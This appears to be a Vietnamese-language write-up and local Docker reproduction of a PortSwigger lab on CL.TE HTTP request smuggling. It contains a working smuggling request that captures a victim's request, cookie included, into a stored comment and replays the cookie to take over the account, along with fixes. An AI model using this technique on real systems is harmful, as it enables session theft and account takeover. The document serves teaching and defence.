# Lab: Exploiting HTTP request smuggling to capture other users' requests (Bản tiếng Việt)

> **PortSwigger Web Security Academy — PRACTITIONER** · tái hiện white-box (Python + Docker, front-end/back-end CL.TE tự viết)
>
> **Format lab gốc:** `https://YOUR-LAB-ID.web-security-academy.net/`
> **Mục tiêu:** smuggle (buôn lậu) một request tới back-end để **request kế tiếp của người dùng được lưu lại** trong ứng dụng, sau đó lấy nó ra và dùng cookie của nạn nhân để truy cập tài khoản của họ.
> **Kiến thức nền:** hiểu [HTTP request smuggling](https://portswigger.net/web-security/request-smuggling).

Bản tái hiện thực hành, white-box: bạn đọc chính xác logic đóng khung (framing) của hai server, điều khiển một desync CL.TE (lệch nhịp CL.TE) để form bình luận nuốt lấy phần đầu request kế tiếp của nạn nhân (kèm header `Cookie` của họ), rồi phát lại cookie đó để đăng nhập với tư cách nạn nhân.

---

## 1. TL;DR — chạy nhanh

```bash
docker compose up --build
```

| Service | URL | Vai trò |
|---|---|---|
| `frontend` | http://academy.lvh.me:3400 | **proxy chỉ đóng khung theo CL + cache theo URL** — điểm vào tấn công |
| `backend` | nội bộ (`backend:3001`) | **origin hiểu TE (chunked)** chứa sink bắt giữ bình luận |

Không có Docker? `pip install -r requirements.txt`, rồi `python backend.py` + `python frontend.py` (Python ≥ 3.11, trỏ `BACKEND_URL` về backend).

```bash
# Build lại / khởi động sạch (kết nối back-end bị desync sau mỗi lần tấn công)
docker compose up --build -d
DOCKER_COMPOSE: docker compose restart backend
# Xóa trạng thái trước khi chạy lại
curl -s 'http://127.0.0.1:3400/reset' -H 'Host: academy.lvh.me:3400' >/dev/null
# Xem desync trực tiếp
docker compose logs -f backend
```

Tài khoản: `wiener:peter` (kẻ tấn công) · **nạn nhân** là `carlos`, cookie phiên của người này được backend cài sẵn là `session=capture-victim` (xem §9 để biết lý do).

---

## 2. Thử thách

Lab có cùng kiến trúc tách front-end/back-end như lab chị em về cache poisoning:

```
browser ──► frontend (:3400)  ──►  backend (:3001)
            • đóng khung body CHỈ bằng Content-Length
            • MỘT kết nối keep-alive duy nhất tới back-end
                                        • tôn trọng Transfer-Encoding: chunked
                                        • keep-alive + đọc qua buffer
```

**Desync CL.TE** cho kẻ tấn công một cách để khiến back-end thực thi **request thứ hai do kẻ tấn công dựng sẵn** mà front-end chưa từng thấy. Request bị smuggle đó đi tới **form bình luận** của blog — và nội dung bình luận được lưu nguyên văn rồi render lại trên bài viết blog.

Mẹo: khai báo `Content-Length` của bình luận bị smuggle **lớn hơn body thật của nó**. Back-end tiếp tục đọc các byte còn thiếu từ buffer của kết nối — và những byte đó chính là **phần đầu của REQUEST KẾ TIẾP** được phục vụ trên cùng kết nối, tức **request của nạn nhân**, kèm header `Cookie`. Toàn bộ prefix bị bắt giữ được lưu làm nội dung bình luận.

| Server | Đóng khung body theo | Request này "kết thúc" khi |
|---|---|---|
| front-end | `Content-Length` | hết toàn bộ thân đòn tấn công (smuggling body) |
| back-end | `Transfer-Encoding` (chunked) | ngay sau chunk `0` |

Những gì back-end đọc như "phần còn lại của body bình luận" chính là những gì nạn nhân gửi tiếp theo. Lưu → xem → copy cookie → đăng nhập với tư cách nạn nhân.

Bắt đầu tại đây:

```
http://academy.lvh.me:3400/            →  mở một bài → "Next post" → Comment
http://academy.lvh.me:3400/login       →  wiener : peter
```

---

## 3. Giải từng bước (bám sát solution chính thức, trên host local)

### Bước 1 — đăng nhập và lấy CSRF token

Đăng nhập `wiener:peter`, mở một bài viết blog, ghi chú input `csrf` ẩn trong
form bình luận. Trang `/login` chính có bảo vệ CSRF; **form bình luận** cũng
mang theo một token, nên request bị smuggle phải chứa một token hợp lệ.

### Bước 2 — xác nhận POST bình luận bình thường, với `comment` ở CUỐI

Gửi một bình luận bình thường. Xác nhận hoạt động đúng:

```
POST /post/comment HTTP/1.1
Cookie: session=<wiener-sid>
Content-Type: application/x-www-form-urlencoded
Content-Length: …

csrf=…&postId=2&name=Normal+User&email=n%40n.net&website=&comment=baseline
```

> **Vì sao `comment` phải ở cuối** (solution chính thức): các byte bắt giữ của
> nạn nhân được nối ngay sau body mà chúng ta gửi. Mỗi byte bị bắt đều rơi vào
> *trường cuối cùng* của form — phần text bình luận — nên không gì phá vỡ quá
> trình parse và mọi thứ đều xuất hiện trong bình luận được lưu.

### Bước 3 — smuggle một POST bình luận quá khổ

Gửi request smuggling CL.TE. Back-end dechunk tại `0`, để lại inner
`POST /post/comment` của ta trong buffer với `Content-Length` **lớn hơn 200
byte** so với body thật:

```
POST / HTTP/1.1
Host: academy.lvh.me:3400
Content-Type: application/x-www-form-urlencoded
Content-Length: 284                 ← front-end đóng khung theo CL
Transfer-Encoding: chunked          ← back-end đóng khung theo TE

0

POST /post/comment HTTP/1.1
Host: academy.lvh.me:3400
Content-Type: application/x-www-form-urlencoded
Cookie: session=<wiener-sid>
Content-Length: 379                 ← body thật + 200 byte bị bắt giữ

csrf=…&postId=5&name=Carlos+Montoya&email=carlos%40normal-user.net&website=&comment=test
```

Back-end giờ đứng chờ thêm 200 byte "body" nữa.

### Bước 4 — nạn nhân ghé thăm

Nạn nhân mô phỏng của chúng ta (kết nối trình duyệt riêng của họ, giống như
victim bot của lab) cũng gửi một bình luận. Vì front-end định tuyến **mọi**
request qua cùng một kết nối back-end dùng chung, back-end tiêu thụ ~200 byte
đầu của request nạn nhân — **dòng request, các header và `Cookie`** — như phần
body bình luận còn thiếu, lưu bình luận, rồi chỉ sau đó mới parse phần còn lại.

### Bước 5 — xem bài viết, tìm request bị bắt giữ

```
GET /post?postId=5
```

![Step 1 - blog post with the comment form](evidence/step-1-blog.png)

Bình luận được lưu chứa request của nạn nhân bị bắt giữ:

```text
testPOST /post/comment HTTP/1.1
Host: academy.lvh.me:3400
Content-Type: application/x-www-form-urlencoded
Cookie: session=capture-victim
X-Forwarded-For: 10.0.0.7
Content-Length: 163

csrf=victim-c…
```

> ⚠ Giống lab chính thức, nạn nhân chỉ duyệt web **từng lúc (intermittently)**
> và kết nối back-end bị desync sau cuộc tấn công — bạn có thể phải lặp lại
> cuộc tấn công (restart back-end giữa các lần thử) vài lần trước khi một lần
> bắt giữ thành công.

Transcript thô ([evidence/raw-capture-transcript.txt](evidence/raw-capture-transcript.txt)).

### Bước 6 — dùng cookie của nạn nhân

Với `session=capture-victim` vừa bắt giữ được, truy cập tài khoản của nạn nhân:

```
GET /my-account
Cookie: session=capture-victim

→ 200 OK   Your username is: carlos   (Congratulations, you solved the lab!)
```

![Step 2 - login page](evidence/step-2-login.png) ![Step 3 - comment form with CSRF token](evidence/step-3-comment-form.png)

---

## 4. White-box: code lỗ hổng trông thế nào

Toàn bộ nằm trong [`frontend.py`](frontend.py) và [`backend.py`](backend.py)
cộng [`http_io.py`](http_io.py) dùng chung — hãy đọc kỹ các comment ngay trong
code.

**Đóng khung phía front-end: CHỈ dùng Content-Length** (`frontend.py` → `read_client_request`):

```python
if "content-length" in headers:
    body = conn.read_exact(int(headers["content-length"]))
return head + b"\r\n\r\n" + body   # TE header forwarded, never used for framing
```

**Đóng khung phía back-end: TE thắng** (`http_io.py` → `read_body`):

```python
if "chunked" in te.lower():
    return conn.read_chunked()     # stops at the 0-chunk; the REST stays buffered
```

**Sink bắt giữ** (`backend.py` → `POST /post/comment`):

```python
data = parse_qs(body.decode("latin-1", "replace"))
...
comment = (data.get("comment") or [""])[0]
COMMENTS.append({"post_id": pid, "name": name, "comment": comment})
```

Body được đọc theo `Content-Length`, nên một `Content-Length` bị smuggle với
kích thước quá khổ khiến `read_exact` tiêu thụ phần đầu của request kế tiếp
trên cùng kết nối — và vì `comment` là trường cuối, các byte bị bắt giữ rơi
vào trong `comment` rồi được lưu + render.

**Luồng dữ liệu của cuộc tấn công:**

```
kẻ tấn công                          back-end (hiểu TE, keep-alive+buffer)
   │  POST /post/comment bị smuggle
   │    Content-Length: body thật + 200
   ▼
route() đọc 200 byte "body" còn thiếu
   │
   ▼  request kế tiếp của nạn nhân đến trên CÙNG kết nối
   │  POST /post/comment HTTP/1.1
   │  Cookie: session=capture-victim    ← 200 byte đầu bị tiêu thụ làm body
   │
   ▼
body bình luận = body của kẻ tấn công + (phần đầu request nạn nhân, gồm Cookie)
   │
   ▼
được lưu + render trên /post?postId=5
   │
   ▼
kẻ tấn công đọc bình luận → copy Cookie → /my-account → solved
```

Khai thác cần ba điều kiện:

```text
Desync CL.TE (front-end dùng CL, back-end dùng TE, kết nối keep-alive dùng chung)
        +
Một sink lưu NGUYÊN VĂN nội dung body của request (form bình luận)
        +
Tham số comment ở CUỐI và Content-Length quá khổ trên request bị smuggle
        =
Phần đầu request của nạn nhân (gồm Cookie) bị lưu lại trong ứng dụng
```

---

## 5. Vì sao "bắt giữ request của người dùng khác"?

Không giống reflected XSS hay CSRF — nơi kẻ tấn công cần nạn nhân thực hiện
một *hành động* cụ thể — nguyên lý khai thác (attack primitive) này bắt giữ
bất cứ thứ gì nạn nhân gửi **tiếp theo** trên kết nối back-end dùng chung, dù
họ đang đăng bình luận, xem trang hay gửi một form. Blob bị bắt giữ là HTTP
thô: dòng request, headers, body. Chính vì vậy nó có thể làm lộ **session
cookie** mà kẻ tấn công chưa từng truy cập được, và leo thẳng tới **chiếm đoạt
tài khoản (account takeover)** (`/my-account`).

Bản tái hiện mô phỏng đúng y phương pháp sư phạm của lab:

1. Form bình luận là **nơi lưu nội dung người dùng** (body của nó được phản
   hồi lại — kênh "request bị lưu").
2. `Content-Length` quá khổ là **núm chỉnh kích thước bắt giữ**: quá nhỏ thì
   trượt mất cookie, quá lớn thì nuốt trọn cả request (gợi ý chính thức nói
   hãy *tăng dần* cho tới khi bắt trọn cookie).
3. Nạn nhân là một **trình duyệt riêng biệt** — bị bắt giữ qua kết nối
   back-end dùng chung, y hệt victim bot mô phỏng của lab.

---

## 6. Xác minh không cần trình duyệt

```bash
# Chuỗi end-to-end đầy đủ (đăng nhập → smuggle → nạn nhân → lấy lại → giải):
python tests/verify_capture.py
```

Ghi chú thủ công:

- Sau mỗi lần tấn công thành công, kết nối back-end dùng chung bị desync —
  hãy restart back-end trước khi chạy lại: `docker compose restart backend`.
- Gợi ý chính thức "tăng Content-Length cho tới khi bắt trọn cookie" tương ứng
  với `extra` trong `tests/verify_capture.py` (mặc định 200).
- `GET /reset` (frontend) xóa kho bình luận.

---

## 7. Cách khắc phục

| Tầng | Hành vi lỗ hổng | Khắc phục |
|---|---|---|
| Đóng khung front-end | chỉ dùng CL; forward nguyên văn `Transfer-Encoding` | từ chối request mang cả CL và TE (RFC 7230 §3.3.3) |
| Kết nối front-end | một kết nối keep-alive bền vững tới origin | khớp từng response với request của nó một cách tường minh; đóng kết nối khi mơ hồ |
| Sink bình luận | chấp nhận Content-Length quá khổ và lưu body nguyên văn | giới hạn kích thước body; kiểm tra lại các trường form; không bao giờ lưu byte request thô |
| Render bình luận | render text đã lưu (có escape, nhưng vẫn phản chiếu nội dung kẻ tấn công kiểm soát) | coi bình luận là dữ liệu và loại bỏ ký tự điều khiển/header |

Phòng thủ theo chiều sâu (defence in depth) cho production:

- Chuẩn hóa đóng khung tại biên (HTTP/2 end-to-end, từ chối nghiêm ngặt
  CL/TE).
- Không dùng chung một kết nối origin cho nhiều client nếu không có sự liên
  kết request/response tường minh.
- Lưu nội dung người dùng vào cơ sở dữ liệu, không bao giờ dán byte request
  thô vào đó.
- Giới hạn `Content-Length` và chặn trần kích thước các trường được lưu.

---

## 8. Checklist học tập

- [ ] Giải thích vì sao đóng khung CL ở front-end và đóng khung TE ở back-end cho phép capture kiểu PRISM.
- [ ] Giải thích vì sao tham số comment phải nằm cuối trong body bị smuggle.
- [ ] Giải thích vì sao `Content-Length` quá khổ khiến back-end tiêu thụ các byte của request kế tiếp.
- [ ] Giải thích vì sao các byte bị bắt giữ bao gồm header `Cookie` của nạn nhân.
- [ ] Tái hiện chuỗi tấn công cục bộ và thu hồi `capture-victim` từ một bình luận.
- [ ] Truy cập `/my-account` bằng cookie bị bắt giữ (đã giải lab).
- [ ] Giải thích cách khắc phục (không bao giờ tin framing đến từ client; không bao giờ lưu byte request thô).

---

## 9. Ghi chú trung thực

- **Nạn nhân được mô phỏng tại chỗ.** Lab chính thức chạy một victim bot thật
  gửi bình luận vào blog sau mỗi vài request. Một trình duyệt local không thể
  chạy tác nhân thứ hai, nên lab này cài sẵn cookie phiên của nạn nhân
  (`session=capture-victim`, user `carlos`) và bộ test gửi một victim
  comment-POST thực tế trên một kết nối riêng. *Cơ chế cần học* — phần đầu
  request của nạn nhân bị nuốt và lưu lại — được giữ nguyên và xác minh đầy
  đủ.
- **`/simulate-victim`** trên backend cài cookie nạn nhân vào *trình duyệt của
  bạn* (helper để tự tay thử bước cuối).
- **Restart giữa các lần thử** — back-end bị lệch nhịp sau mỗi lần tấn công;
  đây không phải bug mà chính là desync mà lab dạy bạn kiểm soát.

---

*Tái hiện white-box cho bộ [PortSwigger Labs write-ups](../../README.md). Nguồn: PortSwigger Web Security Academy — [Exploiting HTTP request smuggling to capture other users' requests](https://portswigger.net/web-security/request-smuggling/exploiting/lab-capture-other-users-requests).*